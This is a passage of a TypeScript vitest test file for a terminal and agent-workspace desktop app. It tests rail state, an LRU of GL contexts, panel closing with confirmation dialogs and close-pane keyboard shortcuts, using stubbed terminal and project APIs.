// @vitest-environment jsdom
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { setPlatform } from "./platform";
import { App, CLOSE_SHORTCUT_REPEAT_MS, GlLru, agentForest, agentMenuEntries, railReducer, type ActiveRow, type AppOptions, type ProcessRow, type RailEntry, type RailStatus, activeRowKey, isProgramPathTitle, isErrorExit, PRE_ADOPT_EVENTS_PER_ID, PRE_ADOPT_EVENT_IDS_MAX } from "./app";
import type { NotifyCenter } from "./notify_center";
import type { TerminalApi } from "./term/panel";
import { emptyAgentTool, frame, stubSettings } from "./term/test-utils";
import { AgentToolsStore, type AgentToolsApi } from "./agent_tools";
import type * as ipc from "./ipc";
import { promptDialog, type CommandForm } from "./dialog";
import { SourcesStore, type SourcesApi, type SourcesListing } from "./sources_store";
import { fixture as sourceFixture, pr as prItem, source as sourceRow } from "./sources/test-utils";
import { readNavProject, readNavTab, readViewSource, writeNavProject, writeNavTab } from "./nav_bar";
import { fakeApi as fakeAutomationApi, gate as autoGate, run as autoRun } from "./automation/runs_fixtures";
import { RUNS_EMPTY } from "./automation/runs_view";

/** A trust prompt listing `lines` as auto-start shell commands. */
function promptOf(lines: string[]): ipc.TrustPromptData {
  return {
    kind: "project",
    root: "/p",
    commands: lines.map((shell, i) => ({ key: `c${i}`, name: `c${i}`, runs: "auto", shell })),
    previous: { state: "first" },
  };
}

/** The command lines a trust prompt lists. */
function shellLines(prompt: ipc.TrustPromptData): string[] {
  return prompt.commands.map((c) => c.shell ?? "");
}
import type { Settings } from "./settings";
import { resetLayoutPatch } from "./layout";
import { BrokerAsks } from "./broker_asks";
import { FakeBroker, fakeAsk, fakeState } from "./broker_fake";

function makeEntry(id: number, over: Partial<RailEntry> = {}): RailEntry {
  return {
    id,
    panel: undefined as unknown as RailEntry["panel"],
    host: document.createElement("div"),
    name: `term-${id}`,
    status: "starting",
    exitCode: null,
    title: null,
    activity: false,
    bell: false,
    attention: null,
    ...over,
  };
}

describe("railReducer", () => {
  it("applies status transitions with their exit codes", () => {
    const entry = makeEntry(1);
    expect(railReducer(entry, { type: "status", status: "running", exitCode: null }).status).toBe("running");
    // exited-0 vs failed (nonzero) — the rail badge keys off the code.
    const exited = railReducer(entry, { type: "status", status: "exited", exitCode: 0 });
    expect(exited.status).toBe("exited");
    expect(exited.exitCode).toBe(0);
    const failed = railReducer(entry, { type: "status", status: "failed", exitCode: 2 });
    expect(failed.status).toBe("failed");
    expect(failed.exitCode).toBe(2);
    const stopped = railReducer(entry, { type: "status", status: "stopped", exitCode: null });
    expect(stopped.status).toBe("stopped");
  });

  it("tracks titles, activity and bell until activation clears them", () => {
    const entry = makeEntry(1);
    expect(railReducer(entry, { type: "title", title: "vim" }).title).toBe("vim");
    const busy = railReducer(railReducer(entry, { type: "activity" }), { type: "bell" });
    expect(busy.activity).toBe(true);
    expect(busy.bell).toBe(true);
    const cleared = railReducer(busy, { type: "activate" });
    expect(cleared.activity).toBe(false);
    expect(cleared.bell).toBe(false);
    // Immutable: the original entry is untouched.
    expect(entry.activity).toBe(false);
    expect(entry.bell).toBe(false);
  });
});

describe("GlLru", () => {
  it("keeps at most `cap` live contexts and evicts the least-recently-used", () => {
    const lru = new GlLru(2);
    expect(lru.acquire(1)).toBeNull();
    expect(lru.acquire(2)).toBeNull();
    expect(lru.size).toBe(2);
    // A third context evicts #1 (oldest), never the just-acquired #3.
    expect(lru.acquire(3)).toBe(1);
    expect(lru.size).toBe(2);
    // Touching #2 again (activation) makes it MRU; #3 is now the victim.
    expect(lru.acquire(2)).toBeNull();
    expect(lru.size).toBe(2);
    expect(lru.acquire(4)).toBe(3);
  });

  it("release forgets an id so it can be re-acquired without eviction", () => {
    const lru = new GlLru(2);
    lru.acquire(1);
    lru.acquire(2);
    lru.release(1);
    expect(lru.size).toBe(1);
    expect(lru.acquire(1)).toBeNull();
    expect(lru.size).toBe(2);
  });

  it("releasing the just-evicted id is a harmless no-op", () => {
    const lru = new GlLru(1);
    lru.acquire(1);
    expect(lru.acquire(2)).toBe(1);
    lru.release(1); // already gone
    expect(lru.size).toBe(1);
  });
});

// --- App integration (fake api) --------------------------------------------

function stubApi(): {
  api: TerminalApi;
  ids: () => number[];
  onFrame: (id: number) => ((buf: ArrayBuffer) => void) | null;
  list: () => { id: number; status: string; exit_code: number | null }[];
  /** OS notifications the app authorized. */
  notified: Array<[string, string]>;
  /** set_notification_level args. */
  levels: Array<[number, string | null, string | null]>;
} {
  const ids: number[] = [];
  const frames = new Map<number, (buf: ArrayBuffer) => void>();
  let next = 1;
  const statuses = new Map<number, string>();
  const notified: Array<[string, string]> = [];
  const levels: Array<[number, string | null, string | null]> = [];
  const api: TerminalApi = {
    createTerminal: vi.fn(async (opts) => {
      const id = next++;
      ids.push(id);
      frames.set(id, opts.onFrame);
      statuses.set(id, "starting");
      return id;
    }),
    writeKey: vi.fn(async () => {}),
    paste: vi.fn(async () => {}),
    mouse: vi.fn(async () => {}),
    resize: vi.fn(async () => {}),
    scroll: vi.fn(async () => {}),
    setDisplayOffset: vi.fn(async () => {}),
    ack: vi.fn(async () => {}),
    requestFull: vi.fn(async () => {}),
    selection: vi.fn(async () => {}),
    copySelection: vi.fn(async () => null),
    search: vi.fn(async () => {}),
    searchNav: vi.fn(async () => {}),
    closeTerminal: vi.fn(async () => null),
    stopTerminal: vi.fn(async () => "closed" as const),
    debugStats: vi.fn(async () => null),
    listTerminals: vi.fn(async () =>
      ids.map((id) => ({ id, name: "shell", status: statuses.get(id) ?? "starting", exit_code: null, cols: 80, rows: 24, seq: 0 })),
    ),
    attachTerminal: vi.fn(async (id) => ({
      id,
      name: "shell",
      status: statuses.get(id) ?? "running",
      exit_code: null,
      cols: 80,
      rows: 24,
      seq: 1,
      kind: "terminal" as const,
      project_id: null,
      agent_tool_id: null,
    })),
    listProjects: vi.fn(async () => []),
    addProject: vi.fn(async () => ({ id: 1, name: "p", path: "/p", icon: null, notificationLevel: null })),
    renameProject: vi.fn(async () => {}),
    setProjectIdentity: vi.fn(async () => {}),
    setProjectSecretScan: vi.fn(async () => {}),
    removeProject: vi.fn(async () => {}),
    pickDirectory: vi.fn(async () => null),
    openProject: vi.fn(async () => ({
      project: { id: 1, name: "p", path: "/p", icon: null, notificationLevel: null },
      trustPending: false,
      trustPrompt: null,
      trustHash: "h",
      processes: [],
    })),
    confirmProjectTrust: vi.fn(async () => {}),
    listProjectProcesses: vi.fn(async () => []),
    startProjectProcess: vi.fn(async () => 42),
    stopProjectProcess: vi.fn(async () => {}),
    restartProjectProcess: vi.fn(async () => 42),
    setNotificationLevel: vi.fn(async (projectId: number, processName: string | null, level: string | null) => {
      levels.push([projectId, processName, level]);
    }),
    osNotify: vi.fn(async (title: string, body: string) => {
      notified.push([title, body]);
    }),
    saveProjectProcess: vi.fn(async () => []),
    deleteProjectProcess: vi.fn(async () => []),
    duplicateProjectProcesses: vi.fn(async () => []),
    setProcessFavorite: vi.fn(async () => {}),
    setProcessAutoRename: vi.fn(async () => {}),
    // Workspace commands.
    listWorkspaceCommands: vi.fn(async () => []),
    saveWorkspaceCommand: vi.fn(async () => []),
    deleteWorkspaceCommand: vi.fn(async () => []),
    startWorkspaceCommand: vi.fn(async () => 42),
    stopWorkspaceCommand: vi.fn(async () => {}),
    restartWorkspaceCommand: vi.fn(async () => 42),
    listAgentTools: vi.fn(async () => ({ tools: [], machine_mode_types: ["claude", "opencode"] as const })),
    upsertAgentTool: vi.fn(async (t) => t),
    deleteAgentTool: vi.fn(async () => {}),
    parseAgentCommand: vi.fn(async () => ({ tool: emptyAgentTool(), docker_detected: false, warnings: [] })),
    // A fake spawn — the id comes from the same counter as shells,
    // the agent block echoes the tool it was asked for.
    spawnAgent: vi.fn(async (req: ipc.SpawnAgentRequestDto) => {
      const id = next++;
      ids.push(id);
      statuses.set(id, "starting");
      return fakeSpawnResponse(id, req);
    }),
    // The json transport's message + event-ring reads.
    sendAgentInput: vi.fn(async (_id: number, _text: string) => ({ delivered: true, waited_ms: 12, seq_before: 0, turn_started_seq: 1 })),
    getAgentEvents: vi.fn(async () => []),
    // Durable records: none stored by default; a start allocates the next id.
    listRecords: vi.fn(async (): Promise<ipc.RecordDto[]> => []),
    getRecordRuns: vi.fn(async (): Promise<ipc.RunDto[]> => []),
    startRecord: vi.fn(async (recordId: string) => {
      const id = next++;
      ids.push(id);
      statuses.set(id, "starting");
      return { record_id: recordId, kind: "agent" as const, term_id: id, run_uuid: `run-${id}`, pending: false };
    }),
    resumeRecord: vi.fn(async (recordId: string, _frames: unknown, sessionId?: string) => {
      const id = next++;
      ids.push(id);
      statuses.set(id, "starting");
      return {
        record_id: recordId,
        kind: "agent" as const,
        term_id: id,
        run_uuid: `run-${id}`,
        session_id: sessionId ?? "saved",
        check: "quiet" as const,
      };
    }),
    removeRecord: vi.fn(async (recordId: string) => ({ record_id: recordId, kind: "agent" as const, removed: true, runs_deleted: 0 })),
    updateAgentRecord: vi.fn(async (recordId: string): Promise<ipc.RecordDto> => ({ record_id: recordId, kind: "agent", name: "", project_id: null, status: "stopped", term_id: null, last_run: null })),
  };
  return {
    api,
    ids: () => ids,
    onFrame: (id: number) => frames.get(id) ?? null,
    list: () => [],
    notified,
    levels,
  };
}

/** The docker-exec opencode tool the agent tests register. */
function dockerTool(id = 3, over: Partial<ipc.AgentToolDto> = {}): ipc.AgentToolDto {
  return {
    id,
    name: "worker",
    tool_type: "opencode",
    program: "opencode",
    args: ["-m", "gateway/model-fast"],
    model: "model-fast",
    runtime: { kind: "docker_exec", container: "dev-worker", user: "dev", workdir: "/workspace/app", tty: true, max_busy_in_container: 1 },
    env: {},
    enabled: true,
    max_busy: null,
    transport: "tty",
    resume_argv: ["-s", "{session_id}"],
    prompt_argv: [],
    session_capture: { kind: "json" },
    ...over,
  };
}

function fakeSpawnResponse(id: number, req: ipc.SpawnAgentRequestDto): ipc.SpawnAgentResponseDto {
  const tool = dockerTool(req.agent_tool_id);
  return {
    process_id: id,
    term_id: id,
    name: req.name ?? tool.name,
    agent_instructions: `You are running as chappa-ai process ${id}.`,
    container: { status: "running", started_at: "2026-08-28T10:00:00Z", uptime_s: 120 },
    agent: {
      tool_id: tool.id,
      tool_type: tool.tool_type,
      model: tool.model,
      runtime: tool.runtime,
      project_id: req.project_id ?? null,
      parent_process_id: null,
      spawned_at_ms: 0,
      spawn_uuid: "u",
      nspid: "pid-file",
      container: null,
      bridge: "ok",
      transport: tool.transport,
      awaiting_input: false,
    },
  };
}

const FLUSH = (): Promise<void> => new Promise((resolve) => setTimeout(resolve, 0));

describe("App", () => {
  it("mounts BLANK — no shell is auto-spawned", async () => {
    const { api, ids } = stubApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false });
    await app.mount();

    // Blank start: mount spawns nothing — empty stack + rail
    // affordances. The workspace COMMANDS header still renders, and the
    // workspace TERMINALS section at zero shows just its header (no row).
    expect(ids()).toEqual([]);
    expect(root.querySelectorAll(".chappa-rail-item").length).toBe(0);
    // The root MUST carry the layout class — without it .chappa-stack collapses
    // to height 0 and every panel is permanently "hidden" (regression).
    expect(root.classList.contains("chappa-app")).toBe(true);
    expect(
      root.querySelector(".chappa-workspace-cmds .chappa-subsection-label")?.textContent,
    ).toBe("COMMANDS");

    // An explicit spawn still works.
    await app.newShell();
    await FLUSH();
    expect(ids()).toEqual([1]);
    expect(root.querySelectorAll(".chappa-rail-item").length).toBe(1);
    expect(root.querySelector(".chappa-rail-name")?.textContent).toBe("shell");
    panelDispose(app);
  });

  it("opens more shells on request and switches the active panel", async () => {
    const { api, ids } = stubApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false });
    await app.mount();
    await app.newShell();
    await app.newShell();
    await FLUSH();

    expect(ids()).toEqual([1, 2]);
    const rows = root.querySelectorAll(".chappa-rail-item");
    expect(rows.length).toBe(2);
    // The newest panel is active; the first one is hidden.
    expect(rows[1].classList.contains("active")).toBe(true);
    const hosts = root.querySelectorAll<HTMLElement>(".chappa-panel-host");
    expect(hosts[1].classList.contains("active")).toBe(true);
    expect(hosts[0].classList.contains("active")).toBe(false);
    panelDispose(app);
  });

  it("closes a panel and activates the remaining one", async () => {
    const { api } = stubApi();
    const root = document.createElement("div");
    const confirmed: string[] = [];
    const app = new App({
      root,
      api,
      confirm: async (name) => {
        confirmed.push(name);
        return true;
      },
    });
    await app.mount();
    await app.newShell();
    await app.newShell();
    await FLUSH();

    // Close the active (second) panel: the first becomes active.
    void app.closePanel(2);
    // The confirm is invoked synchronously — only the ANSWER is async.
    expect(confirmed).toEqual(["shell"]);
    await FLUSH();
    const rows = root.querySelectorAll(".chappa-rail-item");
    expect(rows.length).toBe(1);
    expect(rows[0].classList.contains("active")).toBe(true);
    expect(api.closeTerminal).toHaveBeenCalledWith(2);
    panelDispose(app);
  });

  it("routes an OS file drop to the ACTIVE panel as one quoted paste", async () => {
    const { api } = stubApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false });
    await app.mount();
    await app.newShell();
    await app.newShell(); // id 2 becomes active
    await FLUSH();

    // Production route: wireEvents feeds this from `tauri://drag-drop`
    // (HTML5 drops never carry OS paths under Tauri's interception).
    app.handleFileDrop(["C:\\tmp\\a b.txt", "C:\\tmp\\c.txt"]);
    expect(api.paste).toHaveBeenCalledTimes(1);
    expect(api.paste).toHaveBeenCalledWith(2, '"C:\\\\tmp\\\\a b.txt" "C:\\\\tmp\\\\c.txt"');

    // Empty drops are ignored.
    app.handleFileDrop([]);
    expect(api.paste).toHaveBeenCalledTimes(1);
    panelDispose(app);
  });

  it("a refused confirmation keeps the running panel", async () => {
    const { api } = stubApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false });
    await app.mount();
    await app.newShell();

    void app.closePanel(1);
    await FLUSH();
    expect(root.querySelectorAll(".chappa-rail-item").length).toBe(1);
    expect(api.closeTerminal).not.toHaveBeenCalled();
    panelDispose(app);
  });

  it("a second close press does not stack a second confirmation", async () => {
    // The confirm is async now (an in-app modal), so a held Ctrl+Shift+W or a
    // double-click on × would otherwise queue a dialog per press.
    const { api } = stubApi();
    const root = document.createElement("div");
    let asked = 0;
    let release: (ok: boolean) => void = () => {};
    const app = new App({
      root,
      api,
      confirm: () =>
        new Promise<boolean>((resolve) => {
          asked += 1;
          release = resolve;
        }),
    });
    await app.mount();
    await app.newShell();

    void app.closePanel(1);
    void app.closePanel(1);
    await FLUSH();
    expect(asked).toBe(1);
    release(true);
    await FLUSH();
    expect(api.closeTerminal).toHaveBeenCalledTimes(1);
    panelDispose(app);
  });

  it("defaults to the in-app modal, never the webview's window.confirm", async () => {
    const { api } = stubApi();
    const nativeConfirm = vi.spyOn(window, "confirm").mockReturnValue(true);
    const root = document.createElement("div");
    const app = new App({ root, api });
    await app.mount();
    await app.newShell();

    const closing = app.closePanel(1);
    await FLUSH();
    expect(nativeConfirm).not.toHaveBeenCalled();
    const dialog = document.querySelector<HTMLElement>(".chappa-dialog-backdrop")!;
    expect(dialog).not.toBeNull();
    expect(dialog.textContent).toContain("Close terminal");
    document.querySelector<HTMLButtonElement>(".chappa-dialog-ok")!.click();
    await closing;
    expect(api.closeTerminal).toHaveBeenCalledWith(1);
    // The modal cleans itself up on resolve.
    expect(document.querySelector(".chappa-dialog-backdrop")).toBeNull();
    nativeConfirm.mockRestore();
    panelDispose(app);
  });
});

describe("closing the pane by key", () => {
  afterEach(() => {
    setPlatform(null);
    vi.useRealTimers();
  });

  const press = (init: KeyboardEventInit): KeyboardEvent => {
    const ev = new KeyboardEvent("keydown", { bubbles: true, cancelable: true, ...init });
    window.dispatchEvent(ev);
    return ev;
  };

  it("closes the active pane with Cmd+W on macOS, asking first for a running one", async () => {
    setPlatform("mac");
    const { api } = stubApi();
    const root = document.createElement("div");
    let asked = 0;
    let answer = false;
    const app = new App({
      root,
      api,
      confirm: async () => {
        asked += 1;
        return answer;
      },
    });
    await app.mount();
    await app.newShell();

    const refused = press({ key: "w", metaKey: true });
    expect(refused.defaultPrevented).toBe(true);
    await FLUSH();
    expect(asked).toBe(1);
    expect(api.closeTerminal).not.toHaveBeenCalled();
    expect(root.querySelectorAll(".chappa-rail-item").length).toBe(1);

    answer = true;
    await new Promise((resolve) => setTimeout(resolve, CLOSE_SHORTCUT_REPEAT_MS + 20));
    press({ key: "w", metaKey: true });
    await FLUSH();
    expect(asked).toBe(2);
    expect(api.closeTerminal).toHaveBeenCalledWith(1);
    panelDispose(app);
  });

  it("closes one pane when the key and the menu both report the same press", async () => {
    setPlatform("mac");
    const { api } = stubApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => true });
    await app.mount();
    await app.newShell();
    await app.newShell();
    expect(root.querySelectorAll(".chappa-rail-item").length).toBe(2);

    press({ key: "w", metaKey: true });
    // The menu's Close Pane for the same Cmd+W.
    app.closeActiveByShortcut();
    await FLUSH();
    expect(api.closeTerminal).toHaveBeenCalledTimes(1);
    expect(root.querySelectorAll(".chappa-rail-item").length).toBe(1);

    // A later press (or the menu item on its own) closes the next one.
    await new Promise((resolve) => setTimeout(resolve, CLOSE_SHORTCUT_REPEAT_MS + 20));
    app.closeActiveByShortcut();
    await FLUSH();
    expect(api.closeTerminal).toHaveBeenCalledTimes(2);
    expect(root.querySelectorAll(".chappa-rail-item").length).toBe(0);
    panelDispose(app);
  });

  /** A mounted app with `n` shells, attached to the document so fields can
   *  take the focus. */
  async function attached(n: number, confirm: () => Promise<boolean> = async () => true) {
    const { api } = stubApi();
    const root = document.createElement("div");
    document.body.appendChild(root);
    const app = new App({ root, api, settings: stubSettings().store, confirm });
    await app.mount();
    for (let i = 0; i < n; i++) await app.newShell();
    const done = (): void => {
      panelDispose(app);
      root.remove();
    };
    return { api, root, app, done };
  }

  /** Let the double-press guard of the last close pass. */
  const nextPress = (): Promise<void> => new Promise((resolve) => setTimeout(resolve, CLOSE_SHORTCUT_REPEAT_MS + 20));

  it("on macOS, Cmd+W in a Settings text field closes Settings, not the pane hidden behind it", async () => {
    setPlatform("mac");
    const { api, root, app, done } = await attached(1);
    root.querySelector<HTMLButtonElement>(".chappa-rail-gear")!.click();
    const pane = app.settingsPaneElement!;
    expect(pane.style.display).toBe("flex");
    const field = pane.querySelector<HTMLInputElement>('input[type="text"]')!;
    field.focus();
    expect(document.activeElement).toBe(field);
    const ev = new KeyboardEvent("keydown", { key: "w", metaKey: true, bubbles: true, cancelable: true });
    field.dispatchEvent(ev);
    expect(ev.defaultPrevented).toBe(true);
    await FLUSH();
    expect(pane.style.display).toBe("none");
    expect(api.closeTerminal).not.toHaveBeenCalled();
    expect(root.querySelectorAll(".chappa-rail-item").length).toBe(1);
    done();
  });

  it("on macOS, the menu's Close Pane with the focus in Settings closes Settings too", async () => {
    setPlatform("mac");
    const { api, root, app, done } = await attached(1);
    root.querySelector<HTMLButtonElement>(".chappa-rail-gear")!.click();
    const pane = app.settingsPaneElement!;
    pane.querySelector<HTMLInputElement>('input[type="text"]')!.focus();
    // What the menu event runs: no key event, the focus says where.
    app.closeByCmdW();
    await FLUSH();
    expect(pane.style.display).toBe("none");
    expect(api.closeTerminal).not.toHaveBeenCalled();
    done();
  });

  it("on macOS, Cmd+W in a drill-in page's text field leaves the page by its back arrow", async () => {
    setPlatform("mac");
    const { api, root, app, done } = await attached(1);
    app.openDashboard();
    const filter = root.querySelector<HTMLInputElement>(".chappa-dash-filter")!;
    filter.focus();
    expect(document.activeElement).toBe(filter);
    filter.dispatchEvent(new KeyboardEvent("keydown", { key: "w", metaKey: true, bubbles: true, cancelable: true }));
    await FLUSH();
    expect(root.querySelector(".chappa-dashboard-open")!.classList.contains("open")).toBe(false);
    expect(api.closeTerminal).not.toHaveBeenCalled();
    // With the panes back on screen, the next Cmd+W closes the active one.
    await nextPress();
    press({ key: "w", metaKey: true });
    await FLUSH();
    expect(api.closeTerminal).toHaveBeenCalledWith(1);
    done();
  });

  it("on macOS, Cmd+W in a dialog's text field closes the dialog as Escape does", async () => {
    setPlatform("mac");
    const { api, root, done } = await attached(1);
    const answer = promptDialog("Name?", { container: root });
    const input = root.querySelector<HTMLInputElement>(".chappa-dialog-input")!;
    expect(document.activeElement).toBe(input);
    input.dispatchEvent(new KeyboardEvent("keydown", { key: "w", metaKey: true, bubbles: true, cancelable: true }));
    expect(await answer).toBeNull();
    expect(root.querySelector(".chappa-dialog-backdrop")).toBeNull();
    await FLUSH();
    expect(api.closeTerminal).not.toHaveBeenCalled();
    done();
  });

  it("on macOS, Cmd+W in a text field beside the panes, or in the terminal, closes the active pane", async () => {
    setPlatform("mac");
    const { api, root, app, done } = await attached(2);
    // The find bar of the pane on screen: a text field in the main area.
    const entries = (app as unknown as { entries: Map<number, RailEntry> }).entries;
    (entries.get(2)!.panel as unknown as { openSearch(): void }).openSearch();
    // Opening the bar focuses its field.
    const find = document.activeElement as HTMLInputElement;
    expect(find.placeholder).toBe("Search…");
    expect(root.contains(find)).toBe(true);
    find.dispatchEvent(new KeyboardEvent("keydown", { key: "w", metaKey: true, bubbles: true, cancelable: true }));
    await FLUSH();
    expect(api.closeTerminal).toHaveBeenCalledWith(2);

    // In the terminal itself: unchanged.
    await nextPress();
    const term = root.querySelector<HTMLTextAreaElement>(".chappa-textarea")!;
    term.focus();
    term.dispatchEvent(new KeyboardEvent("keydown", { key: "w", metaKey: true, bubbles: true, cancelable: true }));
    await FLUSH();
    expect(api.closeTerminal).toHaveBeenCalledWith(1);
    done();
  });

  it("elsewhere, Ctrl+Shift+W in a Settings text field still closes the active pane", async () => {
    setPlatform("other");
    const { api, root, app, done } = await attached(1);
    root.querySelector<HTMLButtonElement>(".chappa-rail-gear")!.click();
    const field = app.settingsPaneElement!.querySelector<HTMLInputElement>('input[type="text"]')!;
    field.focus();
    field.dispatchEvent(new KeyboardEvent("keydown", { key: "W", ctrlKey: true, shiftKey: true, bubbles: true, cancelable: true }));
    await FLUSH();
    expect(api.closeTerminal).toHaveBeenCalledWith(1);
    expect(app.settingsPaneElement!.style.display).toBe("flex");
    done();
  });

  it("leaves Ctrl+W to the terminal elsewhere and closes with Ctrl+Shift+W", async () => {
    setPlatform("other");
    const { api } = stubApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => true });
    await app.mount();
    await app.newShell();

    const word = press({ key: "w", ctrlKey: true });
    expect(word.defaultPrevented).toBe(false);
    await FLUSH();
    expect(api.closeTerminal).not.toHaveBeenCalled();

    press({ key: "W", ctrlKey: true, shiftKey: true });
    await FLUSH();
    expect(api.closeTerminal).toHaveBeenCalledWith(1);
    panelDispose(app);
  });
});

function panelDispose(app: App): void {
  // Teardown without tripping the confirm dialogs: close all directly.
  (app as unknown as { entries: Map<number, RailEntry> }).entries.forEach((e) => e.panel.dispose());
  // A finished test's app must not hear the next test's keys: one press
  // reaching two apps acts twice (a page closed by one, the pane by the other).
  window.removeEventListener("keydown", (app as unknown as { onWindowKeydown: (e: KeyboardEvent) => void }).onWindowKeydown);
}

// --- project view --------------------------------------------------

/** A TerminalApi stub with controllable project state + call recording. */
function projectApi(over: {
  projects?: ipc.ProjectInfoDto[];
  openResult?: ipc.OpenProjectResult;
  /** What the fake native picker answers (null = cancelled). */
  picked?: string | null;
} = {}): {
  api: TerminalApi;
  calls: {
    openProject: number[];
    startProcess: Array<[number, string]>;
    stopProcess: Array<[number, string]>;
    restartProcess: Array<[number, string]>;
    confirmTrust: Array<[number, boolean]>;
    /** the EXACT wire args of add_project (path + explicit name; null = the
     *  modal's untouched-name answer). */
    addProject: Array<[string, string | null | undefined]>;
    /** [id, new name] of every rename_project call. */
    renameProject: Array<[number, string]>;
    /** the switcher row's 🗑 (2026-08-31) */
    removeProject: number[];
    /** [title, start] of every pick_directory call. */
    pickDirectory: Array<[string | undefined, string | undefined]>;
    /** [project, process, level] of every set-level call. */
    setLevel: Array<[number, string | null, string | null]>;
    osNotify: Array<[string, string]>;
    /** [projectId, originalName, def] of every save_project_process. */
    saveProcess: Array<[number, string | null, ipc.ProcessDefDto]>;
    deleteProcess: Array<[number, string]>;
    /** [sourceId, names, targetId]. */
    duplicate: Array<[number, string[], number]>;
    favorite: Array<[number, string, boolean]>;
    autoRename: Array<[number, string, boolean]>;
    /** Every project id an import was requested for. */
  };
} {
  const projects = over.projects ?? [
    { id: 1, name: "chappa-ai", path: "/p/chappa-ai", icon: null, notificationLevel: null },
  ];
  const openResult = over.openResult ?? {
    project: projects[0],
    trustPending: false,
    trustPrompt: null,
    trustHash: "h",
    processes: [
      {
        name: "import + summarize on open",
        command: "py app/summarize.py",
        status: "stopped",
        autoStart: true,
        autoRestart: false,
        restartWhenChanged: [],
        termId: null,
        exitCode: null,
        notificationLevel: null,
        workingDir: null,
        env: {},
        favorite: false,
        disableAutoRename: false,
      },
      {
        name: "chappa-ai tui",
        command: "py app/tui.py",
        status: "stopped",
        autoStart: false,
        autoRestart: false,
        restartWhenChanged: [],
        termId: null,
        exitCode: null,
        notificationLevel: null,
        workingDir: null,
        env: {},
        favorite: false,
        disableAutoRename: false,
      },
    ],
  };
  const calls = {
    openProject: [] as number[],
    startProcess: [] as Array<[number, string]>,
    stopProcess: [] as Array<[number, string]>,
    restartProcess: [] as Array<[number, string]>,
    confirmTrust: [] as Array<[number, boolean]>,
    addProject: [] as Array<[string, string | null | undefined]>,
    renameProject: [] as Array<[number, string]>,
    removeProject: [] as number[],
    pickDirectory: [] as Array<[string | undefined, string | undefined]>,
    setLevel: [] as Array<[number, string | null, string | null]>,
    osNotify: [] as Array<[string, string]>,
    saveProcess: [] as Array<[number, string | null, ipc.ProcessDefDto]>,
    deleteProcess: [] as Array<[number, string]>,
    duplicate: [] as Array<[number, string[], number]>,
    favorite: [] as Array<[number, string, boolean]>,
    autoRename: [] as Array<[number, string, boolean]>,
  };
  let next = 1;
  const api: TerminalApi = {
    createTerminal: vi.fn(async () => 900),
    writeKey: vi.fn(async () => {}),
    paste: vi.fn(async () => {}),
    mouse: vi.fn(async () => {}),
    resize: vi.fn(async () => {}),
    scroll: vi.fn(async () => {}),
    setDisplayOffset: vi.fn(async () => {}),
    ack: vi.fn(async () => {}),
    requestFull: vi.fn(async () => {}),
    selection: vi.fn(async () => {}),
    copySelection: vi.fn(async () => null),
    search: vi.fn(async () => {}),
    searchNav: vi.fn(async () => {}),
    closeTerminal: vi.fn(async () => null),
    stopTerminal: vi.fn(async () => "closed" as const),
    debugStats: vi.fn(async () => null),
    listTerminals: vi.fn(async () => []),
    attachTerminal: vi.fn(async (id: number) => ({
      id,
      name: "adopted",
      status: "running",
      exit_code: null,
      cols: 80,
      rows: 24,
      seq: 1,
      kind: "terminal" as const,
      project_id: null,
      agent_tool_id: null,
    })),
    listProjects: vi.fn(async () => projects),
    addProject: vi.fn(async (path: string, name?: string | null) => {
      calls.addProject.push([path, name]);
      return { id: 2, name: name ?? "other", path, icon: null, notificationLevel: null };
    }),
    setProjectIdentity: vi.fn(async () => {}),
    setProjectSecretScan: vi.fn(async () => {}),
    renameProject: vi.fn(async (id: number, name: string) => {
      calls.renameProject.push([id, name]);
    }),
    removeProject: vi.fn(async (id: number) => {
      calls.removeProject.push(id);
    }),
    pickDirectory: vi.fn(async (title?: string, start?: string) => {
      calls.pickDirectory.push([title, start]);
      return over.picked ?? null;
    }),
    openProject: vi.fn(async (id: number) => {
      calls.openProject.push(id);
      return openResult;
    }),
    confirmProjectTrust: vi.fn(async (id: number, run: boolean) => {
      calls.confirmTrust.push([id, run]);
    }),
    listProjectProcesses: vi.fn(async () => openResult.processes),
    startProjectProcess: vi.fn(async (id: number, name: string) => {
      calls.startProcess.push([id, name]);
      return next++;
    }),
    stopProjectProcess: vi.fn(async (id: number, name: string) => {
      calls.stopProcess.push([id, name]);
    }),
    restartProjectProcess: vi.fn(async (id: number, name: string) => {
      calls.restartProcess.push([id, name]);
      return next++;
    }),
    setNotificationLevel: vi.fn(
      async (projectId: number, processName: string | null, level: string | null) => {
        calls.setLevel.push([projectId, processName, level]);
      },
    ),
    osNotify: vi.fn(async (title: string, body: string) => {
      calls.osNotify.push([title, body]);
    }),
    // The fake "file" is `openResult.processes`; the mutation stubs
    // answer the list the way Rust does (rows after the reload).
    saveProjectProcess: vi.fn(async (id: number, originalName: string | null, def: ipc.ProcessDefDto) => {
      calls.saveProcess.push([id, originalName, def]);
      const row: ipc.ProjectProcessDto = {
        name: def.name,
        command: def.command,
        status: "stopped",
        autoStart: def.autoStart,
        autoRestart: def.autoRestart,
        restartWhenChanged: def.restartWhenChanged,
        termId: null,
        exitCode: null,
        notificationLevel: null,
        workingDir: def.workingDir,
        env: Object.fromEntries(def.env),
        favorite: false,
        disableAutoRename: false,
      };
      const idx = openResult.processes.findIndex((p) => p.name === originalName);
      if (idx >= 0) openResult.processes[idx] = { ...openResult.processes[idx], ...row };
      else openResult.processes.push(row);
      return openResult.processes;
    }),
    deleteProjectProcess: vi.fn(async (id: number, name: string) => {
      calls.deleteProcess.push([id, name]);
      openResult.processes = openResult.processes.filter((p) => p.name !== name);
      return openResult.processes;
    }),
    duplicateProjectProcesses: vi.fn(async (sourceId: number, names: string[], targetId: number) => {
      calls.duplicate.push([sourceId, names, targetId]);
      return [];
    }),
    setProcessFavorite: vi.fn(async (projectId: number, processName: string, favorite: boolean) => {
      calls.favorite.push([projectId, processName, favorite]);
    }),
    setProcessAutoRename: vi.fn(async (projectId: number, processName: string, disabled: boolean) => {
      calls.autoRename.push([projectId, processName, disabled]);
    }),
    listWorkspaceCommands: vi.fn(async () => []),
    saveWorkspaceCommand: vi.fn(async () => []),
    deleteWorkspaceCommand: vi.fn(async () => []),
    startWorkspaceCommand: vi.fn(async () => 900),
    stopWorkspaceCommand: vi.fn(async () => {}),
